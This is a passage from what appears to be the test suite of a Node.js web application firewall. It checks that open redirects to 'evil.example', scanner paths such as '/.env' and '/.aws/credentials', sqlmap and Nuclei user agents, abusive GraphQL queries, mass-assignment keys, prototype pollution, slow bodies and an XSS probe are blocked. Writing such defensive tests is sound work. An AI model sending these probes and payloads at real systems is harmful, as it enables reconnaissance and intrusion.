    // of them than it keeps must not switch the check off.
    const padding = Array.from({ length: 24 }, (_, i) => 'pad' + i + '=' + encodeURIComponent('/filler/' + i)).join('&');
    const padded = await request(app.port, { path: '/go?' + padding + '&to=' + encodeURIComponent('//evil.example/x') });
    assert.equal(padded.status, 403, 'the target is still judged past the candidate cap');
    assert.equal(padded.headers.location, undefined);
    // ... and an ordinary redirect of a padded request is still allowed
    assert.equal((await request(app.port, { path: '/go?' + padding + '&to=' + encodeURIComponent('/account') })).status, 302);
  } finally { await app.stop(); }
  app = await start(Object.assign({ openRedirect: 'strict', allowedRedirectHosts: ['partner.example'] }, QUIET), handler);
  try {
    assert.equal((await go(app, '/account')).status, 302);
    assert.equal((await go(app, 'https://partner.example/in')).status, 302);
    assert.equal((await go(app, 'https://elsewhere.example/page')).status, 403);
  } finally { await app.stop(); }
});

test('known scanner paths, attack tools and bots', async () => {
  let app = await start(QUIET);
  try {
    for (const p of ['/.env', '/.git/config', '/wp-login.php', '/phpmyadmin/', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/actuator/env', '/backup.sql', '/index.php', '/cgi-bin/test.cgi', '/config.json.bak', '/.aws/credentials', '/server-status']) {
      assert.equal((await request(app.port, { path: p })).status, 403, p);
    }
    for (const p of ['/.well-known/security.txt', '/environment', '/blog/wp-themes-review', '/api/config', '/phpinfo-guide', '/docs/git-basics']) {
      assert.equal((await request(app.port, { path: p })).status, 200, p);
    }
    assert.equal((await request(app.port, { path: '/', headers: { 'user-agent': 'sqlmap/1.8.4#stable (https://sqlmap.org)' } })).status, 403);
    assert.equal((await request(app.port, { path: '/', headers: { 'user-agent': 'Mozilla/5.0 (compatible; Nuclei - Open-source project)' } })).status, 403);
    assert.equal((await request(app.port, { path: '/', headers: { 'user-agent': 'Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)' } })).status, 200, 'a declared AI crawler reads the site');
    assert.equal((await request(app.port, { path: '/', headers: { 'user-agent': 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' } })).status, 200, 'a search crawler is not one of them');
    assert.equal((await request(app.port, { path: '/', noUserAgent: true })).status, 200);
  } finally { await app.stop(); }
  // Declared AI crawlers are rate-limited by default: they read the site, at a pace a person could keep up with.
  app = await start(Object.assign({ aiCrawlers: { max: 3 } }, QUIET));
  try {
    const crawl = (ua) => request(app.port, { path: '/page', headers: { 'user-agent': ua } }).then((r) => r.status);
    const gpt = 'Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)';
    assert.deepEqual([await crawl(gpt), await crawl(gpt), await crawl(gpt), await crawl(gpt)], [200, 200, 200, 429]);
    assert.equal(await crawl('Mozilla/5.0 AppleWebKit/537.36 (compatible; ClaudeBot/1.0)'), 200, 'each crawler has its own budget');
    assert.equal(await crawl('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15'), 200, 'and a person is not a crawler');
  } finally { await app.stop(); }
  app = await start(Object.assign({ aiCrawlers: 'block', emptyUserAgent: 'block', scanner: { allowPaths: ['/index.php'] } }, QUIET));
  try {
    assert.equal((await request(app.port, { path: '/', headers: { 'user-agent': 'Mozilla/5.0 (compatible; GPTBot/1.2; +https://openai.com/gptbot)' } })).status, 403);
    assert.equal((await request(app.port, { path: '/', headers: { 'user-agent': 'Mozilla/5.0 AppleWebKit/537.36 (compatible; ClaudeBot/1.0)' } })).status, 403);
    assert.equal((await request(app.port, { path: '/', noUserAgent: true })).status, 403);
    assert.equal((await request(app.port, { path: '/index.php' })).status, 200, 'a path the application really serves can be exempted');
  } finally { await app.stop(); }
});

test('GraphQL limits', async () => {
  const app = await start(Object.assign({ graphql: { maxDepth: 5, maxAliases: 5, introspection: false } }, QUIET));
  try {
    const gql = (query, path) => request(app.port, { path: path || '/graphql', body: JSON.stringify({ query }), headers: JSON_TYPE });
    assert.equal((await gql('{ user(id: 1) { name posts { title } } }')).status, 200);
    assert.equal((await gql('{ a { b { c { d { e { f { g } } } } } } }')).status, 400);
    assert.equal((await gql('{ ' + Array.from({ length: 8 }, (_, i) => 'a' + i + ': user(id: ' + i + ') { name }').join(' ') + ' }')).status, 400);
    assert.equal((await gql('{ __schema { types { name } } }')).status, 400);
    assert.equal((await gql('query { ...A } fragment A on Q { ...B } fragment B on Q { ...A }')).status, 400);
    const batch = await request(app.port, { path: '/graphql', body: JSON.stringify(Array.from({ length: 20 }, () => ({ query: '{ me { id } }' }))), headers: JSON_TYPE });
    assert.equal(batch.status, 400);
    assert.equal((await request(app.port, { path: '/graphql?query=' + encodeURIComponent('{ a { b { c { d { e { f { g } } } } } } }') })).status, 400);
    assert.equal((await gql('{ a { b { c { d { e { f { g } } } } } } }', '/api/notes')).status, 200, 'other routes are not parsed as GraphQL');
  } finally { await app.stop(); }
});

test('mass assignment: body keys a route never accepts', async () => {
  const app = await start(Object.assign({ routes: [{ path: '/api/users', methods: ['POST', 'PATCH'], denyKeys: ['role', 'isAdmin', 'verified'] }] }, QUIET));
  try {
    const post = (path, body) => request(app.port, { path, body: JSON.stringify(body), headers: JSON_TYPE });
    assert.equal((await post('/api/users', { name: 'Ann', email: 'ann@example.com' })).status, 200);
    assert.equal((await post('/api/users', { name: 'Ann', role: 'admin' })).status, 400);
    assert.equal((await post('/api/users/7', { profile: { isAdmin: true } })).status, 400);
    assert.equal((await post('/api/orders', { role: 'gift' })).status, 200);
  } finally { await app.stop(); }
});

test('prototype pollution at run time is detected and undone', async () => {
  const app = await start(QUIET, (req, res) => {
    // eslint-disable-next-line no-extend-native
    if (req.url === '/pollute') Object.prototype.ironwallTestPolluted = 'yes';
    res.end('ok');
  });
  try {
    await request(app.port, { path: '/pollute' });
    assert.equal(({}).ironwallTestPolluted, undefined, 'the property was removed again');
    assert.ok(app.reasons().includes('proto.runtime-pollution'));
  } finally {
    delete Object.prototype.ironwallTestPolluted;
    await app.stop();
  }
});

test('a body that arrives too slowly is given up on', async () => {
  const app = await start(Object.assign({ limits: { bodyTimeout: '300ms' } }, QUIET));
  try {
    const out = await raw(app.port, 'POST /a HTTP/1.1\r\nHost: a\r\nUser-Agent: t\r\nContent-Type: application/json\r\nContent-Length: 50\r\n\r\n{"a":', 1500);
    assert.match(out, /^HTTP\/1\.1 408/);
    assert.ok(app.reasons().includes('body.timeout'));
  } finally { await app.stop(); }
});

test('wrap() protects a plain request listener', async () => {
  const http = require('node:http');
  const ironwall = require('..');
  const { listen, close } = require('./helpers/http');
  const wall = ironwall(Object.assign({ log: false }, QUIET));
  const server = http.createServer(wall.wrap((req, res) => res.end('hello')));
  const port = await listen(server);
  try {
    assert.equal((await request(port, { path: '/' })).body, 'hello');
    assert.equal((await request(port, { path: '/?q=%3Cscript%3Ealert(1)%3C/script%3E' })).status, 403);
  } finally { await close(server); wall.close(); }
  void wait;
});
